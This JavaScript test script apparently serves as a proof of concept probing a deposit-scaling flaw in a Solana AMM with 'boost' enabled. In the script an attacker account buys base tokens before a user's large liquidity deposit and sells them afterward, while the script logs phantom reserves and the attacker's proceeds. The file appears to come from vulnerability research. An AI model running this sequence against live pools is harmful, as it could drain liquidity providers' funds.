// Pass 2: deposit-scaling phantom test with boost active (no burns).
const { setup, BN, pda, ata, WSOL, PUMP_ID, AMM_ID } = require("./lib");
const { migrateAccounts } = require("./builders");
const { Transaction, SystemProgram } = require("@solana/web3.js");
const spl = require("@solana/spl-token");

function errCode(r) {
  const m = (r.logs || []).join(" ").match(/Error Code: (\w+)/);
  return m ? m[1] : (r.err || "").slice(0, 80);
}

(async () => {
  const H = await setup();
  const { pump, amm, K } = H;
  const atk = K.attacker, user = K.user, admin = K.admin;
  const ev = (pid) => H.eventAuthority(pid);
  const T22 = spl.TOKEN_2022_PROGRAM_ID;
  const log = (s) => console.log(s);

  // enable boost globally (admin)
  let ix = await amm.methods.setBoostAuthority().accounts({
    admin: admin.publicKey, globalConfig: H.ammGlobalConfig, boostAuthority: admin.publicKey, systemProgram: SystemProgram.programId,
  }).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [admin]);
  ix = await amm.methods.toggleBoost(true).accounts({
    admin: admin.publicKey, globalConfig: H.ammGlobalConfig,
  }).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [admin]);

  const c = await H.makeCoin();
  const uAta = await H.ensureAta(user.publicKey, c.mint.publicKey, T22, user);
  const accs = H.v3Accounts(c.mint.publicKey, c.bc, user.publicKey, uAta);
  ix = await pump.methods.buyExactQuoteInV3(new BN("200000000000"), new BN(1), { 0: false }).accounts(accs).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [user]);
  const mig = migrateAccounts(H, c.mint.publicKey, c.bc, user.publicKey);
  const boostAuthPre = pda([Buffer.from("boost_vault"), mig._pool.toBuffer()], AMM_ID);
  ix = await pump.methods.migrateV2().accounts(mig).remainingAccounts([
    { pubkey: boostAuthPre, isSigner: false, isWritable: true },
    { pubkey: ata(boostAuthPre, WSOL, spl.TOKEN_PROGRAM_ID), isSigner: false, isWritable: true },
  ]).instruction();
  let r = await H.trySend(new Transaction().add(H.cu(1_400_000), ix), [user]);
  log(`migrate with boost: ok=${r.ok} ${r.ok ? "" : errCode(r)}`);
  const pool = mig._pool;
  // init_boost allocates boost from pool quote
  ix = await amm.methods.initBoost().accounts({
    pool, globalConfig: H.ammGlobalConfig, creator: K.creator.publicKey, baseMint: c.mint.publicKey, quoteMint: WSOL,
    poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
    boostVaultAuthority: boostAuthPre, boostVault: ata(boostAuthPre, WSOL, spl.TOKEN_PROGRAM_ID),
    quoteTokenProgram: spl.TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
    associatedTokenProgram: spl.ASSOCIATED_TOKEN_PROGRAM_ID, eventAuthority: ev(AMM_ID), program: AMM_ID,
  }).instruction();
  r = await H.trySend(new Transaction().add(H.cu(), ix), [K.creator]);
  log(`initBoost: ok=${r.ok} ${r.ok ? "" : errCode(r)}`);
  const boostAuth = pda([Buffer.from("boost_vault"), pool.toBuffer()], AMM_ID);
  const boostVaultAta = ata(boostAuth, WSOL, spl.TOKEN_PROGRAM_ID);
  const phantom = async () => {
    const ps = await H.poolState(pool);
    const bv = await H.tokenBal(boostVaultAta);
    return { ph: BigInt(ps.virtualQuoteReserves.toString()) + BigInt(ps.creatorFees.toString()) + BigInt(ps.protocolFees.toString()) - bv, ps, bv };
  };
  let st = await phantom();
  log(`post-migrate: virtual=${st.ps.virtualQuoteReserves} boostVault=${st.bv} fees=${BigInt(st.ps.creatorFees.toString()) + BigInt(st.ps.protocolFees.toString())} phantom=${st.ph} lpSupply=${st.ps.lpSupply}`);

  // attacker buys base pre-deposit (to sell later)
  await H.ensureAta(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID, atk);
  await H.send(new Transaction().add(SystemProgram.transfer({ fromPubkey: atk.publicKey, toPubkey: ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID), lamports: 50_000_000_000 }), spl.createSyncNativeInstruction(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID))), [atk]);
  await H.ensureAta(atk.publicKey, c.mint.publicKey, T22, atk);
  await H.ensureAta(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID, admin);
  const ammAccs = (u) => ({
    pool, user: u.publicKey, globalConfig: H.ammGlobalConfig, baseMint: c.mint.publicKey, quoteMint: WSOL,
    userBaseTokenAccount: ata(u.publicKey, c.mint.publicKey, T22), userQuoteTokenAccount: ata(u.publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
    poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
    baseTokenProgram: T22, quoteTokenProgram: spl.TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
    userVolumeAccumulator: H.userVolumeAccumulator(AMM_ID, u.publicKey), feeConfig: H.ammFeeConfig,
    buybackFeeRecipient: ata(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
    eventAuthority: ev(AMM_ID), program: AMM_ID,
  });
  ix = await amm.methods.buyExactQuoteInV2(new BN("10000000000"), new BN(1)).accounts(ammAccs(atk)).instruction();
  r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
  const atkBase = await H.tokenBal(ata(atk.publicKey, c.mint.publicKey, T22));
  log(`atk buy 10 SOL: ok=${r.ok} base=${atkBase}`);
  st = await phantom();
  log(`pre-deposit: virtual=${st.ps.virtualQuoteReserves} phantom=${st.ph} poolQ=${await H.tokenBal(ata(pool, WSOL, spl.TOKEN_PROGRAM_ID))}`);

  // user deposits LARGE LP (50% of supply)
  const lpMint = H.lpMint(pool);
  await H.ensureAta(user.publicKey, lpMint, T22, user);
  await H.ensureAta(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID, user);
  await H.send(new Transaction().add(SystemProgram.transfer({ fromPubkey: user.publicKey, toPubkey: ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID), lamports: 100_000_000_000 }), spl.createSyncNativeInstruction(ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID))), [user]);
  const depAccs = {
    pool, user: user.publicKey, globalConfig: H.ammGlobalConfig, baseMint: c.mint.publicKey, quoteMint: WSOL,
    lpMint, userBaseTokenAccount: uAta, userQuoteTokenAccount: ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
    userPoolTokenAccount: ata(user.publicKey, lpMint, T22),
    poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
    baseTokenProgram: T22, quoteTokenProgram: spl.TOKEN_PROGRAM_ID, token2022Program: T22,
    associatedTokenProgram: spl.ASSOCIATED_TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
    eventAuthority: ev(AMM_ID), program: AMM_ID,
  };
  const ps0 = await H.poolState(pool);
  const lpAmt = (BigInt(ps0.lpSupply.toString()) / 2n).toString();
  const uQ0 = await H.tokenBal(ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  const uB0 = await H.tokenBal(uAta);
  ix = await amm.methods.deposit(new BN(lpAmt), new BN("1000000000000000"), new BN("1000000000000")).accounts(depAccs).instruction();
  r = await H.trySend(new Transaction().add(H.cu(), ix), [user]);
  const uQ1 = await H.tokenBal(ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  const uB1 = await H.tokenBal(uAta);
  st = await phantom();
  log(`deposit 50% LP: ok=${r.ok} quotePaid=${uQ0 - uQ1} basePaid=${uB0 - uB1} virtual=${st.ps.virtualQuoteReserves} phantom=${st.ph} poolQ=${await H.tokenBal(ata(pool, WSOL, spl.TOKEN_PROGRAM_ID))} ${r.ok ? "" : errCode(r)}`);

  // attacker sells all base now
  const aq0 = await H.tokenBal(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  ix = await amm.methods.sellV2(new BN(atkBase.toString()), new BN(0)).accounts(ammAccs(atk)).instruction();
  r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
  const aq1 = await H.tokenBal(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  st = await phantom();
  log(`atk sell post-deposit: ok=${r.ok} proceeds=${aq1 - aq0} (spent 10 SOL) phantom=${st.ph} poolQ=${await H.tokenBal(ata(pool, WSOL, spl.TOKEN_PROGRAM_ID))}`);

  // user withdraws the deposited LP
  const lpBal = await H.tokenBal(ata(user.publicKey, lpMint, T22));
  const uQ2 = await H.tokenBal(ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  const uB2 = await H.tokenBal(uAta);
  ix = await amm.methods.withdraw(new BN(lpBal.toString()), new BN(0), new BN(0)).accounts(depAccs).instruction();
  r = await H.trySend(new Transaction().add(H.cu(), ix), [user]);
  const uQ3 = await H.tokenBal(ata(user.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
  const uB3 = await H.tokenBal(uAta);
  st = await phantom();
  log(`user withdraw: ok=${r.ok} quoteGot=${uQ3 - uQ2} baseGot=${uB3 - uB2} phantom=${st.ph} virtual=${st.ps.virtualQuoteReserves}`);
  console.log("deposit-scaling test done");
})().catch((e) => { console.error(e); process.exit(1); });
